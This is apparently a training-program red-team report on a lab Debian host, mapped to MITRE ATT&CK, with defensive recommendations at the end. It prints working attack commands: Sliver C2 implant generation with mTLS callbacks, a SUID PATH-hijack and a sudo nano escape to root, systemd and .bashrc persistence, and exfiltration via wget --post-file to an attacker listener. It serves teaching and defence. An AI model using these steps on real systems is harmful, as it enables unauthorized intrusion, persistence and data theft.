# 🐉 Bazaarjo Adversary Simulation Report (`Sliver C2 & MITRE ATT&CK`)

**Red Team / Adversary Simulation Operator:** Rawan Semrin  
**Program:** NCSC — Masar Cybersecurity Training (Adversary Emulation & C2 Operations)  
**Target Environment:** Bazaarjo Debian Linux Host (`10.10.10.129` — `Linux kernel 2.6.32-5-amd64`)  
**C2 Framework & Attack Host:** `Sliver C2` (`mTLS://10.10.10.128:8888`) on Kali Linux (`10.10.10.128`)  
**Classification:** `TLP:WHITE` — Educational & Offensive Security Portfolio Case Study  

---

## 1. Executive Summary & MITRE ATT&CK Kill Chain Mapping

Following threat intelligence analysis of an Advanced Persistent Threat (`APT`) targeting **Bazaarjo**, a full-lifecycle adversary simulation was conducted using the **Sliver Command & Control (`C2`)** framework. The engagement emulated initial implant delivery (`mTLS`), dual privilege escalation vectors (`SUID` PATH hijacking and `sudo nano` escape), multi-layered persistence (`systemd` service and `.bashrc` scripting), data staging (`tar`), and dual-channel exfiltration (`Sliver C2` tunnel and `HTTP POST`).

| Kill Chain Phase | Simulated TTP | MITRE ATT&CK ID & Name | Bazaarjo Operational Execution |
| :--- | :--- | :--- | :--- |
| **Initial Access / C2** | Ingress Tool Transfer & `mTLS` Implant | `T1105` — Ingress Tool Transfer | Generated `debian_implant` (`linux/amd64`) and staged via Python HTTP (`8080`) into `/tmp`. |
| **Privilege Escalation** | `SUID` Binary `PATH` Hijacking | `T1548.001` — Setuid and Setgid | Hijacked relative `service` call in `/usr/local/bin/suid-env` via `/tmp/service` to spawn `root`. |
| **Privilege Escalation** | `NOPASSWD` `sudo nano` Escape | `T1548.003` — Sudo and Sudo Caching | Abused `sudo nano` command execution (`^R` ➔ `^X` ➔ `reset; sh 1>&0 2>&0`) for `UID=0`. |
| **Persistence** | Malicious `systemd` Unit | `T1569.003` — System Services: Systemctl | Created `/etc/systemd/system/bazaarjo.service` (`Restart=always`) to launch implant at boot. |
| **Persistence / Execution** | Shell Profile & Wrapper Script | `T1059.004` — Unix Shell | Authored `/tmp/bazaarjo_script.sh` and appended background execution hook into `~/.bashrc`. |
| **Collection / Packaging** | Local Archive Staging | `T1560.001` — Archive via Utility | Packaged `/etc/hostname`, `/etc/hosts`, and persistence script into `/tmp/bazaarjo_data.tar`. |
| **Exfiltration (`C2`)** | Encrypted `mTLS` C2 Transfer | `T1041` — Exfiltration Over C2 Channel | Exfiltrated `10,240 bytes` (`bazaarjo_data.tar`) directly over active Sliver `mTLS` session. |
| **Exfiltration (`Web`)** | Outbound `HTTP POST` Upload | `T1567` — Exfiltration Over Web Service | Uploaded archive via `wget --post-file` to custom Python HTTP listener on port `9999`. |

---

## 2. Phase-by-Phase Technical Execution

### Phase 1: Implant Generation & `mTLS` C2 Establishment (`T1105`)
Generated a Linux `amd64` Sliver implant configured for mutual TLS (`mTLS`) callbacks to `10.10.10.128:8888`, staged it over HTTP, and established interactive session `CONDEMNED_NATURAL`:

```bash
sliver > generate --os linux --arch amd64 --mtls 10.10.10.128:8888 --skip-symbols --save /home/kali/Desktop/debian_implant
sliver > sessions
sliver > use 314849b8
sliver (CONDEMNED_NATURAL) > shell
```

<p align="center">
  <img src="images/01-sliver-c2-implant-session.png" alt="Sliver C2 Implant Generation and Active mTLS Session" width="850" />
</p>

### Phase 2: Dual Privilege Escalation (`T1548.001` & `T1548.003`)
* **Vector A — `SUID` Binary `PATH` Hijacking (`/usr/local/bin/suid-env`):** Discovered custom `SUID` binary invoking `service` without an absolute path; prepended `/tmp` to `$PATH` with a malicious `service` wrapper executing `/bin/bash -p` to obtain `root`.
* **Vector B — `sudo nano` Shell Escape:** Enumerated `sudo -l` revealing `(root) NOPASSWD: /usr/bin/nano`, executing `reset; sh 1>&0 2>&0` inside Nano's command prompt to spawn a root shell (`uid=0(root)`).

```bash
echo "/bin/bash -p" > /tmp/service && chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/suid-env
```

<p align="center">
  <img src="images/02-suid-path-hijack-root.png" alt="Root Escalation via SUID Binary PATH Manipulation" width="850" />
</p>
---

### Phase 3: Multi-Layered Persistence (`T1569.003` & `T1059.004`)
Established redundant survival across both system reboots and user interactive logins:
1. **Systemd Service (`/etc/systemd/system/bazaarjo.service`):** Configured `ExecStart=/tmp/debian_implant` with `Restart=always` under `multi-user.target`.
2. **Scripted `.bashrc` Hook (`/tmp/bazaarjo_script.sh`):** Created a background wrapper script and appended `(/tmp/bazaarjo_script.sh &) > /dev/null 2>&1` to `~/.bashrc`.

<p align="center">
  <img src="images/03-systemd-service-persistence.png" alt="Systemd Service Persistence Configuration" width="850" />
</p>
<p align="center">
  <img src="images/04-bashrc-script-persistence.png" alt="Shell Script and .bashrc User Persistence" width="850" />
</p>

### Phase 4 & 5: Archive Collection & Dual Exfiltration (`T1560.001`, `T1041`, `T1567`)
Collected host configuration files (`/etc/hostname`, `/etc/hosts`) alongside the persistence script into `/tmp/bazaarjo_data.tar` (`10,240 bytes`), then exfiltrated the archive via two distinct channels:
1. **Native C2 Exfiltration (`T1041`):** `download /tmp/bazaarjo_data.tar /home/kali/Desktop/bazaarjo_exfiltrated.tar` inside Sliver C2.
2. **Web Service Exfiltration (`T1567`):** `wget --post-file=/tmp/bazaarjo_data.tar http://10.10.10.128:9999` received by a custom Python `BaseHTTPRequestHandler` listener.

<p align="center">
  <img src="images/05-sliver-c2-exfiltration.png" alt="Data Exfiltration Over Encrypted Sliver C2 Tunnel" width="850" />
</p>
<p align="center">
  <img src="images/06-http-post-web-exfiltration.png" alt="Data Exfiltration Over HTTP POST Web Listener" width="850" />
</p>

---

## 3. Defensive Detections & Remediation Recommendations

1. **Eliminate Insecure `SUID` & `sudo` Configurations (`T1548`):** Remove custom `SUID` binaries invoking relative paths, enforce `secure_path` in `/etc/sudoers`, and revoke `NOPASSWD` `sudo` privileges on interactive editors (`nano`, `vim`, `less`, `awk`).
2. **Monitor Persistence Locations (`T1569.003` & `T1059.004`):** Enable `auditd` file-integrity rules on `/etc/systemd/system/`, `/etc/init.d/`, and user shell profiles (`~/.bashrc`, `~/.profile`) to alert on unauthorized service creation.
3. **Egress Network Inspection & `mTLS` Detection (`T1041` & `T1567`):** Restrict outbound non-proxy traffic from internal servers, block unauthorized high ports (`8888`, `9999`), and inspect anomalous `HTTP POST` uploads from server subnets.
